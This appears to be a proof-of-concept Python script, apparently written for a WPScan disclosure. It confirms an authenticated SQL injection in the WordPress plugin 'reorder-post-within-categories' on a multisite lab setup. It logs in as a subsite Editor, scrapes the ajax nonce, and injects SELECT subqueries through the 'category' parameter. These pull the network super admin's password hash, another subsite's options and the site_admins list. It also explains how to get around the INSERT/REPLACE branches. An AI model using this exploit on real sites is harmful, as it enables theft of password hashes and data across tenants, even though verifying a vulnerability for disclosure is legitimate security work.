"""Multisite confirmation for the reorder-post-within-categories Editor SQL injection.

Run from the HOST, not from inside a container: WordPress multisite routes by hostname, so a request
carrying Host: host.docker.internal does not match any row in wp_blogs and WordPress bounces it to
the network home.  That 302 looks exactly like "the Editor cannot reach the page", which is why this
is a host-side script.

The question WPScan's Editor+ policy actually asks is not "does it still work on multisite" but
"does it cross the multisite boundary" - so the payloads below deliberately target the three things
a subsite Editor must never see: the network-global users table, another subsite's options, and
wp_sitemeta.  A read of the attacker's OWN subsite is included as a positive control.
"""
import re
import sys

import requests

sys.stdout.reconfigure(encoding="utf-8", errors="replace")

BASE = "http://localhost:8080"
SUB = "/sub2"
USER, PW = "rtmseditor", "Rtms_pw_2026"
TERM, POST = 2, 3
NONCE_RE = re.compile(r'"deefuseNounceUserOrdering"\s*:\s*"([a-f0-9]+)"', re.I)


def hexlit(s: str) -> str:
    return "0x" + s.encode().hex()


def main() -> int:
    s = requests.Session()
    s.post(f"{BASE}{SUB}/wp-login.php",
           data={"log": USER, "pwd": PW, "wp-submit": "Log In", "testcookie": "1"},
           cookies={"wordpress_test_cookie": "WP Cookie check"}, timeout=60)
    if not any(c.name.startswith("wordpress_logged_in_") for c in s.cookies):
        print("[!] login failed")
        return 1
    print(f"[1] logged in on subsite 2 as {USER!r} (Editor there, member of nothing else)")

    r = s.get(f"{BASE}{SUB}/wp-admin/edit.php?page=re-orderPost-post", timeout=60)
    m = NONCE_RE.search(r.text)
    print(f"[2] GET the reorder screen on subsite 2 -> HTTP {r.status_code} ({len(r.text)} bytes)")
    if not m:
        print("    [-] no nonce; cannot continue")
        return 1
    nonce = m.group(1)
    print(f"    [+] nonce obtained: {nonce}")

    shots = [
        ("rt_ms_superadmin", "SELECT user_pass FROM wp_users WHERE ID=1",
         "NETWORK-GLOBAL  super admin password hash (wp_users is shared by the whole network)"),
        ("rt_ms_crosssite",
         f"SELECT option_value FROM wp_3_options WHERE option_name={hexlit('rt_other_site_secret')}",
         "CROSS-SUBSITE   an option on subsite 3, where this user has no role at all"),
        ("rt_ms_sitemeta",
         f"SELECT meta_value FROM wp_sitemeta WHERE meta_key={hexlit('site_admins')} LIMIT 1",
         "NETWORK OPTIONS wp_sitemeta site_admins - super-admin-only data"),
        ("rt_ms_ownsite",
         f"SELECT option_value FROM wp_2_options WHERE option_name={hexlit('blogname')}",
         "POSITIVE CONTROL  the attacker's own subsite"),
    ]

    print("\n[3] firing one injection per target (each writes into the attacker's own wp_2_postmeta)")
    # _save_order has TWO branches and they need different tuple widths:
    #   no existing _rpwc2 rows -> INSERT INTO wp_N_postmeta (post_id, meta_key, meta_value)  = 3 cols
    #   otherwise               -> REPLACE INTO wp_N_postmeta VALUES ...                      = 4 cols
    # The very first injection creates a _rpwc2 row, so every later shot lands in the REPLACE branch
    # and a 3-column tuple is rejected by MySQL - which reads as "the target is protected" when it
    # is nothing of the kind.  (This exact mistake produced a false "not reproduced" once already.)
    # Sending both widths makes the shot branch-agnostic.
    for key, select, label in shots:
        codes = []
        for tup in (f"({POST}, {hexlit(key)}, ({select}))",              # INSERT branch
                    f"(NULL, {POST}, {hexlit(key)}, ({select}))"):       # REPLACE branch
            payload = f"{TERM}), {tup} -- "
            resp = s.post(f"{BASE}{SUB}/wp-admin/admin-ajax.php", timeout=60, data={
                "action": "user_ordering", "deefuseNounceUserOrdering": nonce,
                "post_type": "post", "order": str(POST), "category": payload, "start": "0"})
            codes.append(str(resp.status_code))
        print(f"    {key:<20} HTTP {'/'.join(codes)}  {label}")

    print("\n[4] read the results back with:")
    print("    docker exec rt_wordpress_wpcli wp eval-file /var/www/html/_rt_ms_read.php "
          "--url=http://localhost:8080/sub2/ --allow-root")
    return 0


if __name__ == "__main__":
    sys.exit(main())
